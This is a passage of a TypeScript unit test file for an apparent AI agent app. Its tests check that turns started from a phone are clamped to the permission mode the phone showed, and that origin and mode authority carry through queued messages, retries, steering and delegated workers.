    const desktopTurn = { busy: true, origin: "desktop" as const, mode: "auto" as const, sandboxed: false };
    expect(phoneMaySteerInto(desktopTurn, "auto", true)).toBe(false);
    expect(phoneMaySteerInto({ ...desktopTurn, sandboxed: undefined }, "auto", true)).toBe(false);
    expect(phoneMaySteerInto({ ...desktopTurn, origin: "phone", sandboxed: true }, "auto", true)).toBe(true);
    expect(phoneMaySteerInto({ ...desktopTurn, busy: false }, "auto", true)).toBe(true);
  });
});


describe("a habit run's origin is that of the turn that runs", () => {
  const own = [user({ origin: "desktop" })];
  const run = { id: "h", busy: true, runtimeMode: "full-access" as RuntimeMode, blocks: own };
  it("a scheduled run stays the habit's, and what it starts has the owner's authority", () => {
    const grants = new TurnGrants();
    grants.begin("h", "desktop", "full-access");
    expect(grants.originOf("h", own, true)).toBe("habit");
    expect(grants.turnOf(run, true)).toMatchObject({ origin: "habit", mode: "full-access" });
    expect(launchOrigins({ action: "sessions.start", grantOrigin: grants.originOf("h", own, true) })).toEqual({ launch: "desktop", report: "desktop" });
    // The turn is over.
    grants.end("h");
    expect(grants.originOf("h", own, true)).toBe("habit");
  });
  it("a turn that phone input joined or started there is the phone's, also after it ended", () => {
    const grants = new TurnGrants();
    grants.begin("h", "desktop", "full-access");
    grants.steer("h", "phone");
    expect(grants.originOf("h", own, true)).toBe("phone");
    grants.begin("h", "phone", "supervised");
    expect(grants.turnOf(run, true).origin).toBe("phone");
    expect(launchOrigins({ action: "sessions.start", grantOrigin: grants.originOf("h", own, true) })).toEqual({ launch: "phone", report: "phone" });
    grants.end("h");
    expect(grants.originOf("h", [...own, user({ origin: "phone" })], true)).toBe("phone");
  });
});

describe("a retry after the mode shown changed", () => {
  const chat = (shownMode: RuntimeMode) => ({ blocks: [user({ origin: "phone", shownMode })] });
  it("Continue from the saved conversation sends the failed turn again within both modes", () => {
    expect(savedShownMode(chat("supervised"), "auto", false)).toBe("supervised");
    expect(savedShownMode(chat("auto"), "supervised", false)).toBe("supervised");
    expect(savedShownMode(chat("supervised"), undefined, false)).toBe("supervised");
    // The failed turn was the desktop's: only what the phone shows now counts.
    expect(savedShownMode({ blocks: [user({ origin: "desktop" })] }, "auto", false)).toBe("auto");
  });
  it("a message of its own has the mode shown for it", () => {
    expect(savedShownMode(chat("supervised"), "auto", true)).toBe("auto");
    expect(savedShownMode(chat("supervised"), undefined, true)).toBe("supervised");
  });
  it("a retry that waited keeps the authority it was submitted with", () => {
    const authority = submissionAuthority(chat("supervised"), { origin: "phone" });
    // Meanwhile the phone sent another message at a higher mode.
    expect(submissionAuthority(chat("auto"), { ...authority })).toEqual({ origin: "phone", shownMode: "supervised" });
  });
  it.each([
    ["phone", { origin: "phone", shownMode: "supervised" }],
    ["desktop", { origin: "desktop" }],
  ] as const)("a %s submission has the same authority on every way to its turn", (origin, kept) => {
    const before = { blocks: [user({ origin, shownMode: "supervised" })] };
    const later = chat("auto");
    const authority = submissionAuthority(before, { origin });
    expect(authority).toEqual(kept);
    // The second pass, after the project was found.
    expect(submissionAuthority(later, { ...authority })).toEqual(kept);
    // From the queue.
    expect(submissionAuthority({ ...later, queuedMessages: [{ id: "q", ...authority }] }, { queuedMessageId: "q" })).toEqual(kept);
    // The failed turn sent again from the saved conversation, with a higher mode shown now.
    expect(submissionAuthority(before, { origin, shownMode: savedShownMode(before, "auto", false) })).toEqual(kept);
    // The owner steers into it: nothing is lifted. The phone steers into it: it is the phone's.
    const grants = new TurnGrants();
    grants.begin("s", origin, "supervised");
    expect(steeredAuthority(before, grants.steer("s", "desktop"))).toEqual(kept);
    expect(steeredAuthority(before, grants.steer("s", "phone"), "supervised")).toEqual({ origin: "phone", shownMode: "supervised" });
  });
  it("a steer delivered late stays within the mode of one that joined meanwhile", () => {
    const now = { blocks: [...chat("auto").blocks, ...chat("supervised").blocks] };
    expect(steeredAuthority(now, "phone", "auto")).toEqual({ origin: "phone", shownMode: "supervised" });
  });
});

describe("first-send worktree creation", () => {
  it("requires desktop origin even for a queued first send", () => {
    const draft = { workspaceMode: "worktree", queuedMessages: [{ id: "q", origin: "phone" as const }] };
    expect(draftWorktreeAction(draft, submissionOrigin(draft, { queuedMessageId: "q" }))).toBe("refuse");
    expect(draftWorktreeAction(draft, "phone")).toBe("refuse");
    expect(draftWorktreeAction(draft, "desktop")).toBe("create");
    expect(draftWorktreeAction({ ...draft, worktreeCwd: "/repo/tree" }, "phone")).toBe("none");
    expect(draftWorktreeAction({}, "phone")).toBe("none");
  });
});

describe("a phone turn runs no higher than the mode the phone showed", () => {
  const MODES = ["supervised", "auto-accept-edits", "auto"] as const;
  const inApp = (mode: RuntimeMode) => at("/Users/me/code/app", mode);
  it.each(MODES.flatMap((mode) => MODES.map((shown) => [mode, shown] as const)))("the session at %s, shown %s", (mode, shown) => {
    const lower = MODES[Math.min(MODES.indexOf(mode), MODES.indexOf(shown))];
    const ctx = { ...PROJECTS, shownMode: shown };
    expect(turnRuntimeMode(inApp(mode), "phone", ctx)).toBe(lower);
    // A steer: only into a turn that is not above it.
    expect(phoneMaySteerInto({ busy: true, origin: "desktop", mode }, phoneCap(inApp("auto"), ctx))).toBe(MODES.indexOf(mode) <= MODES.indexOf(shown));
    // It never raises, and is not about the desktop's own turns.
    expect(turnRuntimeMode(at("/Users/me", mode), "phone", ctx)).toBe("supervised");
    expect(turnRuntimeMode(inApp(mode), "desktop", ctx)).toBe(mode);
  });
  it("full access is clamped first; a missing mode is an older phone, an unknown one is supervised", () => {
    expect(phoneTurnMode(inApp("full-access"), { ...PROJECTS, shownMode: "auto" })).toBe("auto");
    expect(phoneTurnMode(inApp("full-access"), { ...PROJECTS, shownMode: "supervised" })).toBe("supervised");
    expect(asShownMode(undefined)).toBeUndefined();
    expect(phoneTurnMode(inApp("auto"), { ...PROJECTS, shownMode: asShownMode(undefined) })).toBe("auto");
    for (const unknown of ["full-access", "AUTO", "yolo", "", null, 2, {}]) expect(asShownMode(unknown)).toBe("supervised");
  });
  it("stays with a queued message through a restart, and with what goes on from the turn", () => {
    const queued = { id: "q", text: "go", attachments: [], origin: "phone", shownMode: "supervised", verbatim: false } as QueuedMessage;
    const [saved] = sanitizeQueuedMessages(sanitizeQueuedMessages([queued]), true);
    expect(saved.shownMode).toBe("supervised");
    expect(submitShownMode({ blocks: [], queuedMessages: [saved] }, { queuedMessageId: "q" })).toBe("supervised");
    expect(sanitizeQueuedMessages([{ ...queued, shownMode: "yolo" as never }], true)[0].shownMode).toBe("supervised");
    expect(sanitizeQueuedMessages([{ ...queued, shownMode: undefined }], true)[0]).not.toHaveProperty("shownMode");
    const chat = { blocks: [user({ origin: "phone", shownMode: "auto-accept-edits" })] };
    // A resume or a retry says nothing of its own.
    expect(submitShownMode(chat, {})).toBe("auto-accept-edits");
    // The next message of an older phone does, by leaving it out.
    expect(submitShownMode(chat, { followsUp: true })).toBeUndefined();
    expect(submitShownMode(chat, { followsUp: true, shownMode: "auto" })).toBe("auto");
    expect(shownModeOf({ blocks: [...chat.blocks, user({ origin: "desktop" })] })).toBeUndefined();
    // A saved draft was not sent, so the turn before it is still the last one, for its mode and its origin.
    const drafted = [user({ origin: "phone", shownMode: "supervised" }), user({ draft: true, origin: "desktop" })];
    expect(shownModeOf({ blocks: drafted })).toBe("supervised");
    expect(turnOriginOf(drafted)).toBe("phone");
  });
});

describe("what a waiting message keeps", () => {
  const phone = { id: "u", role: "user" as const, text: "a", origin: "phone" as const, shownMode: "supervised" as const };
  const row = { id: "q", text: "Continue", attachments: [], origin: "phone" as const };
  it("the origin and the mode in force for it", () => {
    expect(submissionAuthority({ blocks: [phone] }, { origin: "phone" })).toEqual({ origin: "phone", shownMode: "supervised" });
    // A message of its own from a phone that says no mode, as before.
    expect(submissionAuthority({ blocks: [phone] }, { origin: "phone", followsUp: true })).toEqual({ origin: "phone" });
    expect(submissionAuthority({ blocks: [phone] }, { origin: "desktop" })).toEqual({ origin: "desktop" });
  });
  it("a Continue saved without a mode has the one of the turn it is for", () => {
    const at = (message: object) => submissionAuthority({ blocks: [phone], queuedMessages: [{ ...row, ...message }] }, { queuedMessageId: "q" });
    expect(at({ continues: true })).toEqual({ origin: "phone", shownMode: "supervised" });
    expect(at({})).toEqual({ origin: "phone" });
  });
  it("the Continue after an Ante's usage limit, and the bubble it shows", () => {
    const chat = { ...newSession("claude", "~"), blocks: [phone], usageLimit: {} };
    const resumed = resumeAnteUsageLimit(chat);
    expect(resumed.queuedMessages?.[0]).toMatchObject({ continues: true, origin: "phone", shownMode: "supervised" });
    expect(resumed.blocks.at(-1)).toMatchObject({ shownMode: "supervised" });
  });
  it("the report on work a phone turn started, and on a chat the phone wrote in", () => {
    const done = { requestId: "r", sessionId: "s", project: "/p", prompt: "p", outcome: { status: "completed", text: "ok" } } as const;
    const ready = vi.fn();
    const batches = new AnteSessionCompletionBatches(ready);
    const origin = { anteId: "a", turn: 1, origin: "phone" as const, shownMode: "supervised" as const };
    batches.watch(origin, "r")(anteSessionCompletionResult(done));
    batches.closeInactive(() => false);
    expect(ready.mock.calls[0][1]).toMatchObject({ origin: "phone", shownMode: "supervised" });
    const child = { ...newSession("claude", "/p"), blocks: [phone] };
    expect(anteSessionCompletionMessage({ ...done, session: child, origin: "desktop" })).toMatchObject({ origin: "phone", shownMode: "supervised" });
  });
  it("what a call from the phone starts, and what an approved one was asked with", () => {
    const base = { action: "sessions.send", grantOrigin: "phone" as const, shownMode: "supervised" as const };
    expect(launchOrigins(base).shownMode).toBe("supervised");
    expect(launchOrigins({ ...base, approved: { origin: "phone", shownMode: "auto-accept-edits" } }).shownMode).toBe("auto-accept-edits");
    expect(launchOrigins({ ...base, grantOrigin: "desktop" }).shownMode).toBeUndefined();
  });
  it("what joins a turn takes the lower mode of both", () => {
    expect(steeredAuthority({ blocks: [phone] }, "phone", "auto")).toEqual({ origin: "phone", shownMode: "supervised" });
    expect(steeredAuthority({ blocks: [{ ...phone, shownMode: "auto" }] }, "phone", "supervised")).toEqual({ origin: "phone", shownMode: "supervised" });
    expect(steeredAuthority({ blocks: [phone] }, "phone")).toEqual({ origin: "phone", shownMode: "supervised" });
    expect(steeredAuthority({ blocks: [phone] }, "desktop", "auto")).toEqual({ origin: "desktop" });
  });
  it("a worker keeps the mode of the turn that delegated it, and gets the lead's for more work", () => {
    const task = { sessionId: "w", phoneOrigin: true, shownMode: "supervised" as const };
    const auto = { blocks: [{ ...phone, shownMode: "auto" as const }] };
    const desktop = { blocks: [{ ...phone, origin: "desktop" as const }] };
    expect(workerAuthority([task], "w", auto, "phone")).toEqual({ origin: "phone", shownMode: "supervised" });
    expect(workerAuthority([task], "w", desktop, "desktop")).toEqual({ origin: "phone", shownMode: "supervised" });
    // Delegated on the desktop, given more while the lead's turn is the phone's.
    expect(workerAuthority([{ sessionId: "w" }], "w", { blocks: [phone] }, "phone")).toEqual({ origin: "phone", shownMode: "supervised" });
    // Saved by a version that did not keep the mode.
    expect(workerAuthority([{ sessionId: "w", phoneOrigin: true }], "w", { blocks: [phone] }, "phone")).toEqual({ origin: "phone", shownMode: "supervised" });
    expect(workerAuthority([{ sessionId: "w" }], "w", desktop, "desktop")).toEqual({ origin: "desktop" });
  });
});
